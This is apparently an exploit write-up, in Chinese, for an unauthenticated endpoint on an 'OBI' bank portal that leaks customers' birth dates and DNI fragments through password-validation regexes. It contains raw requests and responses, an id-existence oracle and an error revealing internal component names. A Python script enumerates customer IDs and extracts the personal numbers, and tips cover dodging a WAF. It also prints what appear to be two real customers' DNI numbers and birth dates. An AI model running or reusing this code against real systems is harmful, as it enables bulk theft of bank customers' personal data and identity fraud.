# OBI 门户 reglas-validacion 未授权 PII oracle

## 结论
`GET /obi/usuarios/api/reglas-validacion/{id_persona}` 完全匿名，按任意 id_persona 返回该客户的口令（clave）校验规则；规则中第 4 条是「个人数字黑名单」，把
**出生年 / 生日 DDMM / 生日 MMDD / DNI 前4位 / DNI 后4位** 五个数字内嵌在负向前瞻正则里，等价于逐条下发该客户的出生日期与 DNI 片段。

影响：可批量、确定性读取银行客户出生日期 + DNI 片段；兼作 id_persona 存在性 oracle；负数 id 泄漏上游组件命名。
边界：对目标本身的 4 位 PIN 穷举增益有限（服务端 4 条规则穷举后仍有 9776/10000 合规，叠加个人数字只再排除 4 个 → 9772），不要指望「缩到数百」。

## 前置条件
- OBI 系门户（`/obi/<module>/` 部署，后端 `Spv.Usuarios.Bff` → `ApiUsuariosObi`）公网可达。
- 零凭据：无 Cookie / Authorization / Token / 验证码 / 会话；无 X-Canal、X-Aplicacion、Origin、Referer（实测全部自定义头去掉后响应逐字节相同）。
- 无 RSA 信封（与 sso/autenticacion、biometria 系列不同，这是普通 GET）。
- 一个 64 位正整数 id_persona（1 .. 9223372036854775807）。
- 本机若挂系统代理：`curl --noproxy '*'` 或 `requests.Session().trust_env=False`，否则代理页/拦截页会造出假 200。

## 请求

### 1) 基线 / 正向（存在且配置了个人数字规则）
```http
GET /obi/usuarios/api/reglas-validacion/13000001 HTTP/1.1
Host: <OBI_HOST>
User-Agent: <浏览器 UA>
Accept: application/json
```
响应 `HTTP/1.1 200`，`Content-Length: 1134`，`Content-Type: application/json; charset=utf-8`：
```json
{"usuario":[4 条正则...],
 "clave":[{...},{...},
          {"regex":"^(?!\\s*$)(?!19|20).*$", ...},
          {"regex":"^(?!\\s*$)(?!.*(1955|1303|0313|1125|0217)).*$",
           "message":"No incluir datos personales (ej.: DNI)"}]}
```
该人已知身份 DNI=11250217、fecha_nacimiento=1955-03-13 → 五元组
`1955 | 1303 (DDMM) | 0313 (MMDD) | 1125 (DNI前4) | 0217 (DNI后4)` 与下发值逐字相同。

另一个 id 区段同样成立：`/reglas-validacion/14718564` → `(?!.*(1959|1610|1016|1350|0000))`，对应 DNI 13500000、生日 1959-10-16。

### 2) 存在性 oracle
```http
GET /obi/usuarios/api/reglas-validacion/99999999 HTTP/1.1
Host: <OBI_HOST>
```
```json
HTTP/1.1 404   (313B)
{"estado":"NotFound","codigo":404,"tipo":"negocio",
 "detalle":"No se encontraron reglas de validación para la persona 99999999",
 "errores":[{"codigo":"404","titulo":"No se encontraron reglas de validación para la persona 99999999",
             "origen":"Spv.Usuarios.Bff","spvtrack_id":"0HNPRLUS0BVIE:00000001"}]}
```
非数字 id（/abc）→ 404 / 0B。

### 3) 参数面 / 内部命名泄露
```http
GET /obi/usuarios/api/reglas-validacion/-1 HTTP/1.1
Host: <OBI_HOST>
```
```json
HTTP/1.1 500   (1174B)
{"estado":"InternalServerError",
 "detalle":"Error al obtener reglas de validación. StatusCode: BadRequest, Content: {...\"origen\":\"ApiUsuariosObi.Controllers.v2._0.ValidationRuleController.Get (ApiUsuariosObi)\",\"detalle\":\"'id_persona' debe estar entre 1 y 9223372036854775807\"...}"}
```

### 4) 脚本化批量（示意）
```python
import re, time, json, requests

s = requests.Session(); s.trust_env = False   # 关键：绕过本机代理
s.verify = False
HOST = "https://<OBI_HOST>"
pat = re.compile(r"\(\?!\.\*\((?:([0-9]{4})\|([0-9]{4})\|([0-9]{4})\|([0-9]{4})\|([0-9]{4}))\)\)")

for pid in range(13000001, 13000100):
    r = s.get(f"{HOST}/obi/usuarios/api/reglas-validacion/{pid}",
              headers={"Accept": "application/json"}, timeout=20)
    if r.status_code != 200:
        continue                       # 404 = id 不存在
    m = pat.search(r.text)
    if m:
        y, ddmm, mmdd, d4, d4b = m.groups()
        print(pid, y, ddmm, mmdd, d4, d4b)   # 出生年/DDMM/MMDD/DNI前4/DNI后4
    time.sleep(2.0)                    # 限速，遇 429 停
```

## 判据
- **成立**：200 + clave 第 4 条正则含 5 个 4 位数字，且与同一 id_persona 在其它 anon 端点已公开的 DNI / 生日逐字对应的分量一致。
- **加强判据**：先用其它来源算预测值、再请求比对（预注册预测），命中率 5/5 才算语义坐实，避免把偶然数字当结论。
- **不成立**：200 但 clave 无个人数字规则（该客户未配置）；或 404（该 id 无档案）。
- **别误判**：去掉自定义头后响应有差异 → 说明确实依赖某头，需记录；响应体长度异常小 → 可能拿到的是代理/WAF 页。

## 与口令爆破的关系（重要边界）
服务端下发的规则集只有 4 条，4 位数字口令穷举后合法空间仍是 9776/10000；再叠加本端点给出的 5 个个人数字只额外排除 4 个（9772/10000）。
→ **本漏洞不能把 PIN 搜索空间压到「数百」**，不要把 PII 泄露包装成口令爆破突破。它的价值在 PII 本身与身份补全，以及 id_persona 存在性判定。

## 失败排查
| 现象 | 原因 |
|---|---|
| 200 但内容是 HTML / 代理页 | 未 `--noproxy '*'` / 未 `trust_env=False` |
| 404 且 body 0B | 路径或模块前缀错（先读匿名 `settings.json` 与 SPA chunk 确认 `/obi/<module>/` 前缀） |
| 403 / 拦截页 | 前置 WAF/边缘按 URL 拦，降速换 UA 重试，不要判为接口不存在 |
| 500 而非 200 | 负数/超大 id（> int64）或非数字；属参数面证据 |
| 200 但无个人数字 | 该客户未配置个人数字规则，换 id_persona |